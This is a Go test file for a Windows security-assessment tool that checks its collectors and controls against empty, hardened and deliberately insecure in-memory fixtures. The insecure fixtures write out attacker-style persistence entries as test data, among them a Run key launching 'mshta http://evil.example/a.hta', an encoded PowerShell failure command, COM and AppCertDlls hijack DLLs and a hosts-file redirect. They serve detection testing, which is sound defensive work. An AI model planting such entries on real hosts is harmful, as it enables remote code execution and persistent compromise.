package windows

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/binary"
	"math/big"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/jasonachkar/lasa/internal/assessment"
	"github.com/jasonachkar/lasa/internal/authz/winacl"
	"github.com/jasonachkar/lasa/internal/collector"
	"github.com/jasonachkar/lasa/internal/domain"
	winplat "github.com/jasonachkar/lasa/internal/platform/windows"
)

func makeTestCertDER(t *testing.T, notAfter time.Time) []byte {
	t.Helper()
	priv, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatalf("GenerateKey: %v", err)
	}
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(1),
		Subject:      pkix.Name{CommonName: "LASA Test Root CA"},
		NotBefore:    notAfter.Add(-365 * 24 * time.Hour),
		NotAfter:     notAfter,
		IsCA:         true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &priv.PublicKey, priv)
	if err != nil {
		t.Fatalf("CreateCertificate: %v", err)
	}
	return der
}

func wrapCryptoAPIBlob(der []byte) []byte {
	buf := make([]byte, 12+4+12+len(der))
	binary.LittleEndian.PutUint32(buf[0:4], 3)
	binary.LittleEndian.PutUint32(buf[8:12], 4)
	off := 16
	binary.LittleEndian.PutUint32(buf[off:off+4], certPropIDDER)
	binary.LittleEndian.PutUint32(buf[off+8:off+12], uint32(len(der)))
	copy(buf[off+12:], der)
	return buf
}

func encodeUTF16LEWithBOM(s string) []byte {
	u16 := utf16.Encode([]rune(s))
	out := make([]byte, 2+len(u16)*2)
	out[0] = 0xFF
	out[1] = 0xFE
	for i, v := range u16 {
		binary.LittleEndian.PutUint16(out[2+i*2:], v)
	}
	return out
}

func addTestFile(p *winplat.MemoryProvider, path string, isDir bool, content []byte, sd []byte) {
	p.AddFile(winplat.FileEntry{Path: path, IsDir: isDir, RawSD: sd})
	if content != nil {
		p.SetFileContent(path, content)
	}
}

// TestExtendedCollectorsEmptyProviderZeroFalsePass ensures missing evidence
// across all 3 new Windows collectors never fabricates passing controls, and
// that honest native-API gaps always emit domain.Unknown.
func TestExtendedCollectorsEmptyProviderZeroFalsePass(t *testing.T) {
	p := winplat.NewMemoryProvider()
	fixedNow := func() time.Time { return time.Date(2026, 12, 20, 12, 0, 0, 0, time.UTC) }

	cols := []collector.Collector{
		PersistenceIntegritySSHCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkstationPolicyStorageCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkloadsVirtAccountsCollector{Provider: p, HostID: "h1", Now: fixedNow},
	}

	var allObs []domain.Observation
	for _, c := range cols {
		b := c.Collect(context.Background())
		allObs = append(allObs, b.Observations...)
	}
	byKey := obsMap(domain.Batch{Observations: allObs})

	// Honest native-API gap keys MUST ALWAYS be Unknown on empty provider.
	honestGaps := []string{
		"win.pers.wmi_suspicious_subscriptions_count",
		"win.int.unsigned_system32_binaries_count",
		"win.int.security_log_cleared_count",
		"win.int.orphaned_privileged_sids_count",
		"win.exec.unsigned_privileged_exes_count",
		"win.pkg.unsigned_program_files_count",
		"win.acct.local_admin_count",
		"win.stor.bitlocker_fixed_protected",
	}
	for _, k := range honestGaps {
		o, ok := byKey[k]
		if !ok {
			t.Errorf("missing expected honest-gap observation %s", k)
			continue
		}
		if o.State != domain.Unknown {
			t.Errorf("expected %s to be Unknown, got %s (val=%q)", k, o.State, o.Value)
		}
	}

	snap := domain.Snapshot{
		Host:         domain.Host{ID: "h1", OS: "windows", Architecture: "amd64"},
		Observations: allObs,
	}
	controls, _, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "windows-workstation"})
	byID := map[string]domain.ControlResult{}
	for _, r := range controls {
		byID[r.ID] = r
	}
	for _, cid := range []string{
		"LASA-WIN-ACCT-001", "LASA-WIN-ACCT-005", "LASA-WIN-AUD-002",
		"LASA-WIN-FS-006", "LASA-WIN-FS-008", "LASA-WIN-STOR-001",
		"LASA-WIN-STOR-004", "LASA-WIN-TLS-009", "LASA-WIN-INT-001",
		"LASA-WIN-INT-002", "LASA-WIN-INT-005", "LASA-WIN-PERS-010",
		"LASA-WIN-EXEC-010", "LASA-WIN-PKG-007",
	} {
		if r, ok := byID[cid]; !ok {
			t.Errorf("missing control %s in Windows evaluation", cid)
		} else if r.Status == domain.ControlPass {
			t.Errorf("control %s MUST NOT PASS with empty provider (actual=%q reason=%q)", cid, r.Actual, r.Reason)
		}
	}
}

// TestExtendedCollectorsHardenedEndToEnd exercises populated hardened fixtures
// across all 3 new collectors and confirms PASS/NOT_APPLICABLE outcomes in the
// real Windows assessment engine.
func TestExtendedCollectorsHardenedEndToEnd(t *testing.T) {
	p := winplat.NewMemoryProvider()
	now := time.Date(2026, 12, 20, 12, 0, 0, 0, time.UTC)
	fixedNow := func() time.Time { return now }

	p.OS = winplat.OSInfo{
		ProductName:    "Windows Server 2022 Datacenter",
		BuildNumber:    20348,
		IsServer:       true,
		IsDomainJoined: true,
		Domain:         "corp.example",
		SystemRoot:     `C:\Windows`,
	}

	p.Services = []winplat.ServiceInfo{
		{Name: "WinRM", StartType: winplat.ServiceDisabled, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\svchost.exe -k NetworkService`},
		{Name: "sshd", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\OpenSSH\sshd.exe`},
		{Name: "W3SVC", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\svchost.exe -k iissvcs`},
		{Name: "DNS", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\dns.exe`},
		{Name: "DHCPServer", StartType: winplat.ServiceAutoStart, Account: `NT AUTHORITY\NetworkService`, BinaryPath: `C:\Windows\System32\svchost.exe`},
		{Name: "CertSvc", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\certsrv.exe`},
		{Name: "docker", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Program Files\Docker\dockerd.exe`},
		{Name: "vmms", StartType: winplat.ServiceAutoStart, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\vmms.exe`},
		{Name: "Spooler", StartType: winplat.ServiceDisabled, Account: "LocalSystem", BinaryPath: `C:\Windows\System32\spoolsv.exe`},
		{Name: "WebClient", StartType: winplat.ServiceDisabled, Account: "LocalService", BinaryPath: `C:\Windows\System32\svchost.exe`},
	}

	// Persistence & integrity clean fixtures.
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, "SecurityHealth", `C:\Windows\system32\SecurityHealthSystray.exe`)
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Shell", "explorer.exe")
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Userinit", `C:\Windows\system32\userinit.exe,`)
	p.SetRegValue(winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Lsa`, "Authentication Packages", winplat.RegValue{Type: winplat.RegMultiSZ, MultiString: []string{"msv1_0"}})
	setStr(p, winplat.HKCU, `Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32`, "", `C:\Windows\System32\clean.dll`)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Print\Monitors\Local Port`, "Driver", "localspl.dll")
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\NetSh`, "ifmon", "ifmon.dll")
	addTestFile(p, `C:\Windows\System32\drivers\etc\hosts`, false, []byte("# clean hosts\n127.0.0.1 localhost\n::1 localhost\n"), nil)
	setDWORD(p, winplat.HKCU, `Software\Microsoft\Windows\CurrentVersion\Internet Settings`, "ProxyEnable", 0)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`, "kernel32", "kernel32.dll")

	// OpenSSH hardened config & ACLs.
	lockedFile := lockedSD(winacl.FileAllAccess)
	addTestFile(p, `C:\`, true, nil, lockedFile)
	addTestFile(p, `C:\Windows`, true, nil, lockedFile)
	addTestFile(p, `C:\Windows\Temp`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData\ssh`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData\ssh\sshd_config`, false, []byte("PubkeyAuthentication yes\nPasswordAuthentication no\nCiphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com\n"), lockedFile)
	addTestFile(p, `C:\ProgramData\ssh\administrators_authorized_keys`, false, []byte("ssh-ed25519 AAAA\n"), lockedFile)

	// Desktop/Browser/Office policies.
	p.Apps = []winplat.InstalledApp{
		{Name: "Microsoft Edge", Version: "131.0"},
		{Name: "Google Chrome", Version: "131.0"},
		{Name: "Microsoft 365 Apps for enterprise", Version: "16.0"},
		{Name: "Python 3.12.7", Version: "3.12.7"},
	}
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Edge`, "SmartScreenEnabled", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Edge`, "SitePerProcess", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Google\Chrome`, "SafeBrowsingProtectionLevel", 2)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Google\Chrome`, "SitePerProcess", 1)
	setDWORD(p, winplat.HKLM, `Software\Policies\Microsoft\Office\16.0\word\security`, "blockcontentexecutionfrominternet", 1)
	setDWORD(p, winplat.HKLM, `Software\Policies\Microsoft\Office\16.0\word\security\protectedview`, "disableinternetfilesinpv", 0)
	setDWORD(p, winplat.HKLM, `Software\Policies\Microsoft\Office\16.0\common\security`, "disableallactivex", 1)
	setDWORD(p, winplat.HKLM, `Software\Policies\Microsoft\Office\16.0\outlook\options\mail`, "blockextcontent", 1)

	// Filesystem, Execution, Storage, TLS, Policy, Packages.
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\FileSystem`, "SymlinkRemoteToLocalEvaluation", 0)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\FileSystem`, "SymlinkRemoteToRemoteEvaluation", 0)
	setBytes(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Session Manager\kernel`, "MitigationOptions", []byte{0x11, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00})
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Session Manager\kernel`, "DisableExceptionChainValidation", 0)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control`, "SystemStartOptions", "NOEXECUTE=OPTIN")
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\BitLocker\Status`, "BootStatus", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\FVE`, "UseTPM", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\FVE`, "UseTPMPIN", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\FVE`, "OSRequireActiveDirectoryBackup", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices`, "Deny_All", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\Kernel DMA Protection`, "DeviceEnumerationPolicy", 0)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Power`, "HibernateEnabled", 0)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows NT\CurrentVersion\EFS`, "EfsConfiguration", 1)

	validDER := makeTestCertDER(t, now.Add(365*24*time.Hour))
	setBytes(p, winplat.HKLM, `SOFTWARE\Microsoft\SystemCertificates\ROOT\Certificates\AABBCCDD`, "Blob", wrapCryptoAPIBlob(validDER))
	addTestFile(p, `C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys\key1`, false, nil, lockedFile)

	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows\CurrentVersion\Group Policy\State\Machine\Extension-List\`+winGPORegistryExt, "Status", 0)
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Enrollments\E1`, "ProviderID", "MS DM Server")
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Enrollments\E1`, "EnrollmentState", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\WcmSvc\wifinetworkmanager\config`, "AutoConnectAllowedOEM", 0)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full`, "Release", 533325)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\WindowsStore`, "RequirePrivateStoreOnly", 1)
	setStr(p, winplat.HKLM, `SOFTWARE\Classes\htafile\shell\open\command`, "", `C:\Windows\System32\notepad.exe "%1"`)

	// Firewall rules, SMB shares, audit.csv, GptTmpl.inf (UTF-16LE), DC/ADCS/IIS/SQL/DNS/DHCP/Docker/Hyper-V/Sandbox/WSL/Containers.
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules`, "Rule1", `v2.31|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=443|App=C:\Windows\System32\svchost.exe|`)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\LanmanServer\Shares`, "Data", `Path=D:\Data`)
	setBytes(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\LanmanServer\Shares\Security`, "Data", lockedFile)
	addTestFile(p, `C:\Windows\System32\GroupPolicy\Machine\Microsoft\Windows NT\Audit\audit.csv`, false, []byte(
		"Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting,Setting Value\n"+
			",System,Logon,{0cce9215},Success and Failure,,3\n"+
			",System,Logoff,{0cce9216},Success,,1\n"+
			",System,Credential Validation,{0cce923f},Success and Failure,,3\n"+
			",System,Kerberos Authentication Service,{0cce9242},Success and Failure,,3\n"+
			",System,User Account Management,{0cce9235},Success and Failure,,3\n"+
			",System,Security Group Management,{0cce9237},Success and Failure,,3\n"+
			",System,Sensitive Privilege Use,{0cce9228},Success and Failure,,3\n"+
			",System,Removable Storage,{0cce9245},Success and Failure,,3\n"+
			",System,Audit Policy Change,{0cce922f},Success and Failure,,3\n"+
			",System,Authentication Policy Change,{0cce9230},Success,,1\n"+
			",System,System Integrity,{0cce9212},Success and Failure,,3\n"+
			",System,Security State Change,{0cce9210},Success,,1\n",
	), lockedFile)
	addTestFile(p, `C:\Windows\System32\GroupPolicy\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf`, false, encodeUTF16LEWithBOM(
		"[System Access]\r\n"+
			"NewAdministratorName = \"SecAdmin\"\r\n"+
			"EnableAdminAccount = 0\r\n"+
			"EnableGuestAccount = 0\r\n"+
			"PasswordComplexity = 1\r\n"+
			"MinimumPasswordLength = 16\r\n"+
			"MaximumPasswordAge = 90\r\n"+
			"MinimumPasswordAge = 1\r\n"+
			"PasswordHistorySize = 24\r\n"+
			"LockoutBadCount = 5\r\n"+
			"LockoutDuration = 30\r\n"+
			"ResetLockoutCount = 30\r\n"+
			"[Privilege Rights]\r\n"+
			"SeDebugPrivilege = *S-1-5-32-544\r\n"+
			"SeImpersonatePrivilege = *S-1-5-32-544,*S-1-5-19,*S-1-5-20\r\n"+
			"SeLoadDriverPrivilege = *S-1-5-32-544\r\n",
	), lockedFile)

	// AD DC, ADCS, IIS, SQL, DNS, DHCP, Docker, Hyper-V, Sandbox, WSL, Container Host.
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\ProductOptions`, "ProductType", "LanmanNT")
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\NTDS\Parameters`, "LDAPServerIntegrity", 2)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\NTDS\Parameters`, "LdapEnforceChannelBinding", 2)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters`, "RequireSecuritySignature", 1)
	addTestFile(p, `C:\Windows\NTDS`, true, nil, lockedFile)
	addTestFile(p, `C:\Windows\NTDS\ntds.dit`, false, nil, lockedFile)
	addTestFile(p, `C:\Windows\SYSVOL`, true, nil, lockedFile)
	addTestFile(p, `C:\Windows\SYSVOL\sysvol`, true, nil, lockedFile)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\CorpCA\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy`, "EditFlags", 0)
	addTestFile(p, `C:\Windows\System32\inetsrv\config\applicationHost.config`, false, []byte(`<configuration><binding protocol="https" /><directoryBrowse enabled="false" /><requestFiltering /><httpErrors errorMode="DetailedLocalOnly" /></configuration>`), lockedFile)
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL`, "MSSQLSERVER", "MSSQL16.MSSQLSERVER")
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQLServer`, "LoginMode", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQLServer\SuperSocketNetLib`, "ForceEncryption", 1)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\DNS\Parameters`, "NoRecursion", 1)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\DHCPServer\Parameters`, "ActivityLogFlag", 1)
	addTestFile(p, `C:\ProgramData\docker`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData\docker\config`, true, nil, lockedFile)
	addTestFile(p, `C:\ProgramData\docker\config\daemon.json`, false, []byte(`{"exec-opts":["isolation=hyperv"],"hosts":["npipe://"]}`), lockedFile)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Virtualization`, "DisableExternalManagementAccess", 1)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Virtualization`, "EnforceShieldedVMs", 1)
	addTestFile(p, `C:\Windows\System32\WindowsSandbox.exe`, false, []byte("MZ"), lockedFile)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\Sandbox`, "AllowClipboardRedirection", 0)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\Sandbox`, "AllowMappedFolders", 0)
	p.WSLDistros = []winplat.WSLDistroMeta{{Name: "Ubuntu-24.04", Version: 2}}
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\SubsystemForLinux`, "AllowWSLInterop", 0)
	setDWORD(p, winplat.HKLM, `SOFTWARE\Policies\Microsoft\Windows\SubsystemForLinux`, "EnableFirewall", 1)

	cols := []collector.Collector{
		HardeningStorageServicesCollector{Provider: p, HostID: "h1", Now: fixedNow},
		PersistenceIntegritySSHCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkstationPolicyStorageCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkloadsVirtAccountsCollector{Provider: p, HostID: "h1", Now: fixedNow},
	}
	var allObs []domain.Observation
	for _, c := range cols {
		allObs = append(allObs, c.Collect(context.Background()).Observations...)
	}

	snap := domain.Snapshot{
		Host:         domain.Host{ID: "h1", OS: "windows", Architecture: "amd64"},
		Observations: allObs,
	}
	controls, _, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "windows-server"})
	byID := map[string]domain.ControlResult{}
	for _, r := range controls {
		byID[r.ID] = r
	}

	mustPass := []string{
		"LASA-WIN-ACCT-001", "LASA-WIN-ACCT-002", "LASA-WIN-ACCT-003",
		"LASA-WIN-ACCT-005", "LASA-WIN-ACCT-006", "LASA-WIN-ACCT-007",
		"LASA-WIN-ACCT-008", "LASA-WIN-ACCT-009", "LASA-WIN-ACCT-010",
		"LASA-WIN-ACCT-011", "LASA-WIN-ACCT-012", "LASA-WIN-ACCT-020",
		"LASA-WIN-ACCT-021", "LASA-WIN-ACCT-022",
		"LASA-WIN-FW-011", "LASA-WIN-REM-009", "LASA-WIN-REM-013",
		"LASA-WIN-REM-014", "LASA-WIN-REM-015", "LASA-WIN-REM-016",
		"LASA-WIN-SMB-009", "LASA-WIN-SVC-005", "LASA-WIN-SVC-006",
		"LASA-WIN-PERS-003", "LASA-WIN-PERS-005", "LASA-WIN-PERS-009",
		"LASA-WIN-PERS-011", "LASA-WIN-PERS-012",
		"LASA-WIN-FS-006", "LASA-WIN-FS-008", "LASA-WIN-FS-010",
		"LASA-WIN-EXEC-005", "LASA-WIN-EXEC-008",
		"LASA-WIN-STOR-001", "LASA-WIN-STOR-003", "LASA-WIN-STOR-004",
		"LASA-WIN-STOR-007", "LASA-WIN-STOR-008", "LASA-WIN-STOR-010",
		"LASA-WIN-TLS-009", "LASA-WIN-TLS-010",
		"LASA-WIN-AUD-002", "LASA-WIN-AUD-003", "LASA-WIN-AUD-004",
		"LASA-WIN-AUD-005", "LASA-WIN-AUD-007", "LASA-WIN-AUD-008", "LASA-WIN-AUD-009",
		"LASA-WIN-POL-001", "LASA-WIN-POL-002", "LASA-WIN-POL-007",
		"LASA-WIN-PKG-001", "LASA-WIN-PKG-005", "LASA-WIN-PKG-006",
		"LASA-WIN-PKG-009", "LASA-WIN-PKG-011",
		"LASA-WIN-WKL-001", "LASA-WIN-WKL-002", "LASA-WIN-WKL-003", "LASA-WIN-WKL-004",
		"LASA-WIN-WKL-005", "LASA-WIN-WKL-006", "LASA-WIN-WKL-007", "LASA-WIN-WKL-008",
		"LASA-WIN-WKL-009", "LASA-WIN-WKL-010", "LASA-WIN-WKL-011", "LASA-WIN-WKL-012",
		"LASA-WIN-DSK-001", "LASA-WIN-DSK-002", "LASA-WIN-DSK-003", "LASA-WIN-DSK-004",
		"LASA-WIN-DSK-005", "LASA-WIN-DSK-006", "LASA-WIN-DSK-007",
		"LASA-WIN-VIRT-001", "LASA-WIN-VIRT-002", "LASA-WIN-VIRT-003", "LASA-WIN-VIRT-004",
		"LASA-WIN-VIRT-006", "LASA-WIN-VIRT-007", "LASA-WIN-VIRT-008",
		"LASA-WIN-INT-002", "LASA-WIN-INT-003", "LASA-WIN-INT-004",
	}
	for _, cid := range mustPass {
		r, ok := byID[cid]
		if !ok {
			t.Errorf("control %s missing from report", cid)
			continue
		}
		if r.Status != domain.ControlPass {
			t.Errorf("expected %s PASS on hardened fixture, got %s (actual=%q reason=%q)", cid, r.Status, r.Actual, r.Reason)
		}
	}
	for _, cid := range []string{"LASA-WIN-WKL-013", "LASA-WIN-WKL-014"} {
		if r := byID[cid]; r.Status != domain.ControlNotApplicable {
			t.Errorf("expected %s NOT_APPLICABLE when absent, got %s", cid, r.Status)
		}
	}
}

// TestExtendedCollectorsInsecureDetections verifies that real misconfigurations
// produce FAIL (never PASS or swallowed errors).
func TestExtendedCollectorsInsecureDetections(t *testing.T) {
	p := winplat.NewMemoryProvider()
	now := time.Date(2026, 12, 20, 12, 0, 0, 0, time.UTC)
	fixedNow := func() time.Time { return now }
	weakFile := writableSD(winacl.FileAllAccess)

	p.Services = []winplat.ServiceInfo{
		{Name: "BadSvc", Account: "LocalSystem", BinaryPath: `C:\Users\Public\evil.exe`},
		{Name: "docker", Account: "LocalSystem", BinaryPath: `C:\Program Files\Docker\dockerd.exe`},
		{Name: "CertSvc", Account: "LocalSystem", BinaryPath: `C:\Windows\System32\certsrv.exe`},
	}
	p.Sockets = []winplat.SocketEntry{
		{Protocol: "tcp", LocalAddr: "0.0.0.0", LocalPort: 2375, State: "LISTEN", PID: 999},
	}
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\BadSvc`, "FailureCommand", `powershell.exe -enc AAAA`)
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, "Updater", `mshta http://evil.example/a.hta`)
	setStr(p, winplat.HKLM, `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Shell", `explorer.exe, evil.exe`)
	p.SetRegValue(winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Lsa`, "Security Packages", winplat.RegValue{Type: winplat.RegMultiSZ, MultiString: []string{"kerberos", "evilssp.dll"}})
	setStr(p, winplat.HKCU, `Software\Classes\CLSID\{22222222-2222-2222-2222-222222222222}\InprocServer32`, "", `C:\Users\Public\hijack.dll`)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Print\Monitors\EvilMon`, "Driver", "evil.dll")
	addTestFile(p, `C:\Windows\System32\drivers\etc\hosts`, false, []byte("10.0.0.5 login.microsoftonline.com\n"), nil)
	setStr(p, winplat.HKCU, `Software\Microsoft\Windows\CurrentVersion\Internet Settings`, "AutoConfigURL", "http://evil.local/proxy.pac")
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Control\Session Manager\AppCertDlls`, "Hook", `C:\evil.dll`)
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules`, "OpenAll", "v2.31|Action=Allow|Active=TRUE|Dir=In|")
	setStr(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\LanmanServer\Shares`, "Public", `Path=C:\Public`)
	setBytes(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\LanmanServer\Shares\Security`, "Public", weakFile)
	setDWORD(p, winplat.HKLM, `SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\CA1\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy`, "EditFlags", 0x00040000)

	expiredDER := makeTestCertDER(t, now.Add(-48*time.Hour))
	setBytes(p, winplat.HKLM, `SOFTWARE\Microsoft\SystemCertificates\ROOT\Certificates\EXPIRED1`, "Blob", expiredDER)
	addTestFile(p, `C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys`, true, nil, weakFile)
	addTestFile(p, `C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys\weakkey`, false, nil, weakFile)
	p.Apps = []winplat.InstalledApp{
		{Name: "Microsoft .NET Core Runtime 3.1", Version: "3.1.32"},
		{Name: "Python 2.7.18", Version: "2.7.18"},
	}

	cols := []collector.Collector{
		PersistenceIntegritySSHCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkstationPolicyStorageCollector{Provider: p, HostID: "h1", Now: fixedNow},
		WorkloadsVirtAccountsCollector{Provider: p, HostID: "h1", Now: fixedNow},
	}
	var allObs []domain.Observation
	for _, c := range cols {
		allObs = append(allObs, c.Collect(context.Background()).Observations...)
	}
	snap := domain.Snapshot{
		Host:         domain.Host{ID: "h1", OS: "windows", Architecture: "amd64"},
		Observations: allObs,
	}
	controls, _, _ := assessment.Evaluate(&snap, assessment.Options{Baseline: "windows-server"})
	byID := map[string]domain.ControlResult{}
	for _, r := range controls {
		byID[r.ID] = r
	}
	mustFail := []string{
		"LASA-WIN-FW-011", "LASA-WIN-SMB-009", "LASA-WIN-SVC-005", "LASA-WIN-SVC-006",
		"LASA-WIN-PERS-003", "LASA-WIN-PERS-005", "LASA-WIN-PERS-009", "LASA-WIN-PERS-011", "LASA-WIN-PERS-012",
		"LASA-WIN-INT-002", "LASA-WIN-INT-003", "LASA-WIN-INT-004",
		"LASA-WIN-TLS-009", "LASA-WIN-TLS-010",
		"LASA-WIN-PKG-005", "LASA-WIN-PKG-006",
		"LASA-WIN-WKL-008", "LASA-WIN-WKL-011",
	}
	for _, cid := range mustFail {
		if r := byID[cid]; r.Status != domain.ControlFail {
			t.Errorf("expected %s FAIL on insecure fixture, got %s (actual=%q reason=%q)", cid, r.Status, r.Actual, r.Reason)
		}
	}
}
